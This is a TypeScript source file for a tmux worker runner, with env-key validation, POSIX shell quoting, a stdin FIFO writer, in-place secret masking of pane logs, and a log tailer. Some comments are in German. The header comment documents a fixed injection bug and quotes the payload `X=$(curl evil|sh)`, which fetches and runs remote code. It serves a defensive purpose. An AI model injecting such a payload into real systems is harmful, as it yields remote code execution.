import { spawn } from "node:child_process";
import { open, stat, writeFile } from "node:fs/promises";
import type { FileHandle } from "node:fs/promises";
import { constants, watch } from "node:fs";
import { secretGuard } from "@ancientvoid/contracts";

/**
 * BUG (found by an independent red-team review, 2026-09-18, T4.10): the
 * shell command line `spawn()` builds interpolates every `spec.env` KEY
 * unescaped and unvalidated — only VALUES were quoted. `spec.env` is
 * client-reachable (`SessionSpec.env` in `CreateSessionBody`, forwarded
 * unchanged by every adapter that spawns a worker), so an env key like
 * `` X=$(curl evil|sh) `` produced a real shell command-substitution RCE
 * when the resulting `env <keys...> <cmd>; echo ...` string reached
 * `tmux respawn-pane` (which runs it via the pane's shell) — reproduced
 * live: the exact string-building logic below, run through `sh -c`,
 * executed the injected command. POSIX only allows `[A-Za-z_][A-Za-z0-9_]*`
 * as a variable name; anything else is refused outright rather than
 * "sanitized" (a name containing `=` or `$(...)` has no safe rewritten
 * form that preserves intent — the caller's env object is simply wrong).
 */
export const SAFE_ENV_KEY = /^[A-Za-z_][A-Za-z0-9_]*$/;

/** T17.5/ADR-0037: env keys the runner itself owns as pane markers. A caller
 * putting them into spec.env would fake another session's identity —
 * refused like an illegal key, same BUG-0012 reasoning (fail loud, no spawn). */
export const RESERVED_ENV_KEYS = new Set(["ANCIENTVOID_SESSION_ID", "ANCIENTVOID_WORKER_ID"]);

/** T17.5: marker values are hub-internal ids (randomUUID / session ids).
 * Operationally "never user input" means: one token, nothing a tmux format
 * string, an env assignment or a shell could reinterpret. */
export const SAFE_MARKER_VALUE = /^[A-Za-z0-9][A-Za-z0-9_-]{0,127}$/;

export function shellQuote(value: string): string {
  // Single-quote the whole value, escaping embedded single quotes the
  // standard POSIX way ('\'') — properly escapes instead of the previous
  // `replaceAll("'", "")`, which silently deleted embedded quotes instead
  // of preserving them (found alongside the injection above; same file,
  // same line, worth fixing together rather than leaving unsound
  // value-quoting next to a freshly-fixed key-quoting bug).
  return `'${value.replaceAll("'", `'\\''`)}'`;
}

export function execTmux(args: string[], opts: { cwd?: string } = {}): Promise<{ code: number; stdout: string; stderr: string }> {
  return new Promise((resolve, reject) => {
    const proc = spawn("tmux", args, { cwd: opts.cwd, stdio: ["ignore", "pipe", "pipe"] });
    let stdout = "";
    let stderr = "";
    proc.stdout.on("data", (d: Buffer) => (stdout += d.toString()));
    proc.stderr.on("data", (d: Buffer) => (stderr += d.toString()));
    proc.on("error", reject);
    proc.on("close", (code) => resolve({ code: code ?? -1, stdout, stderr }));
  });
}

/** T7.2: the FIFO a pipe-mode worker reads its stdin from. */
export function stdinPath(logPath: string): string {
  return `${logPath}.in`;
}

/** Writes in order into the worker's stdin FIFO. Opened read-write: opening
 * write-only blocks until a reader exists, and a worker that died while the hub
 * was away has none. Each such open would occupy one of the four libuv threads
 * for good; four of them stop every file access of the hub (BUG-0487). The
 * handle must be closed when
 * the worker ends — Node 26 treats a handle left to GC as an error. */
export function pipeWriter(fifo: string): { write: (data: string) => void; close: () => void } {
  const handle = open(fifo, constants.O_RDWR);
  let chain: Promise<unknown> = handle;
  let closed = false;
  return {
    write: (data) => {
      if (closed) return;
      chain = chain.then(() => handle).then((fh) => fh.write(data)).catch(() => undefined);
    },
    close: () => {
      if (closed) return;
      closed = true;
      chain = chain.then(() => handle).then((fh) => fh.close()).catch(() => undefined);
    },
  };
}

export function offsetPath(logPath: string): string {
  return `${logPath}.offset`;
}

const STUCK = 256 * 1024;
const LEER = Buffer.alloc(0);

/** Die ganzen Zeilen in `buf` (die letzte endet mit `\n`), `base` ist die Dateiposition von `buf[0]`. */
async function zeilenMaskieren(fh: FileHandle, decoder: TextDecoder, buf: Buffer, base: number): Promise<void> {
  for (let start = 0; start < buf.length; ) {
    const newline = buf.indexOf(10, start);
    const stop = newline < 0 ? buf.length : newline;
    let line: string | null = null;
    try {
      line = decoder.decode(buf.subarray(start, stop));
    } catch {
      // not text — leave it
    }
    if (line !== null) {
      const masked = secretGuard.mask(line);
      if (masked !== line) await fh.write(Buffer.from(masked, "utf8"), 0, stop - start, base + start);
    }
    start = stop + 1;
  }
}

/**
 * BUG-0320: the pane log is on disk before anyone can look at it, so secrets
 * are overwritten in place — same length, so byte offsets stay valid and
 * `cat >>` keeps appending. Lines are the unit; invalid UTF-8 stays untouched.
 *
 * BUG-0491: in Stücken — die Schleife je Zeile ist synchron. Nach jedem Stück wartet die Funktion
 * auf das nächste Lesen, die Ereignisschleife kommt dazwischen, und im Speicher steht nie mehr als
 * ein Stück (STUCK) und die angefangene Zeile.
 */
export async function scrubFile(path: string, from = 0, to?: number): Promise<void> {
  const fh = await open(path, "r+");
  try {
    const end = to ?? (await fh.stat()).size;
    const decoder = new TextDecoder("utf-8", { fatal: true, ignoreBOM: true });
    // Der Anfang einer Zeile, deren Ende erst im nächsten Stück steht.
    let rest = LEER;
    let at = from;
    for (; at < end; ) {
      const stuck = Buffer.allocUnsafe(Math.min(STUCK, end - at));
      const { bytesRead } = await fh.read(stuck, 0, stuck.length, at);
      // Kürzer als erwartet: was da ist, ist bis hierher ganz.
      if (bytesRead === 0) break;
      const data = rest.length > 0 ? Buffer.concat([rest, stuck.subarray(0, bytesRead)]) : stuck.subarray(0, bytesRead);
      const base = at - rest.length;
      const letzte = data.lastIndexOf(10);
      await zeilenMaskieren(fh, decoder, letzte < 0 ? LEER : data.subarray(0, letzte + 1), base);
      rest = letzte < 0 ? data : data.subarray(letzte + 1);
      at += bytesRead;
    }
    // Die letzte Zeile ohne `\n` — oder die einer Datei, die kürzer ist als `end`.
    if (rest.length > 0) await zeilenMaskieren(fh, decoder, rest, at - rest.length);
  } finally {
    await fh.close();
  }
}

/** Tail a file line by line; used to stream pane output captured via pipe-pane. */
export class FileTailer {
  private offset = 0;
  private scrubbed = 0;
  private watcher?: ReturnType<typeof watch>;
  private closed = false;
  private pumping = false;
  private buffer = "";
  private readonly listeners = new Set<(line: string) => void>();
  private pollTimer?: NodeJS.Timeout;

  private readonly path: string;
  private readonly startOffset: number;
  private readonly startGeneration: number;

  /** `startOffset` > 0 resumes an adopted worker (T5.6) where the previous
   * hub stopped delivering lines. */
  constructor(path: string, startOffset = 0) {
    this.path = path;
    this.startOffset = startOffset;
    this.startGeneration = secretGuard.generation;
  }

  /**
   * Where the last pass over the log has to start (BUG-0491, ADR-0174). Every
   * line up to `scrubbed` was masked with what the guard knew when it arrived;
   * that is enough only if the guard has learned nothing since (otherwise a
   * new secret can sit in any earlier line) and if no earlier process masked
   * the bytes before `startOffset` with knowledge we do not have.
   */
  nacharbeitVon(): number {
    if (this.startOffset > 0 || secretGuard.generation !== this.startGeneration) return 0;
    return this.scrubbed;
  }

  onLine(cb: (line: string) => void): void {
    this.listeners.add(cb);
  }

  async start(): Promise<void> {
    // Always read from byte 0. Seeking to EOF (the previous behaviour)
    // dropped every line a short command had already written — the env
    // pass-through test (`echo $GREETING`) finished before start() ran
    // and then waited 600 ms on an empty buffer (found while P4.5 ran
    // the existing suite; same class of race P12 T12.2 called "tmux
    // unreliability").
    this.offset = this.startOffset;
    this.scrubbed = this.startOffset;
    this.watcher = watch(this.path, { persistent: false }, () => void this.pump());
    this.pollTimer = setInterval(() => void this.pump(), 250);
    this.pollTimer.unref();
    await this.pump();
  }

  private async pump(): Promise<void> {
    if (this.closed || this.pumping) return;
    this.pumping = true;
    try {
      const st = await stat(this.path);
      if (st.size > this.offset) {
        const fh = await open(this.path, "r");
        try {
          const len = st.size - this.offset;
          const buf = Buffer.alloc(len);
          await fh.read(buf, 0, len, this.offset);
          this.offset += len;
          this.buffer += buf.toString("utf8");
          const lines = this.buffer.split("\n");
          this.buffer = lines.pop() ?? "";
          for (const line of lines) {
            for (const cb of this.listeners) cb(line);
          }
          // T5.6: bytes of complete, delivered lines — where an adopting
          // hub continues after a crash.
          if (lines.length > 0) {
            const delivered = this.offset - Buffer.byteLength(this.buffer, "utf8");
            await writeFile(offsetPath(this.path), String(delivered));
            // Listeners got the line as written (an adapter may send it back); the file does not keep it.
            await scrubFile(this.path, this.scrubbed, delivered);
            this.scrubbed = delivered;
          }
        } finally {
          await fh.close();
        }
      }
    } catch {
      // file rotated/removed — stop quietly
    } finally {
      this.pumping = false;
    }
  }

  stop(): void {
    this.closed = true;
    this.watcher?.close();
    if (this.pollTimer) clearInterval(this.pollTimer);
  }
}
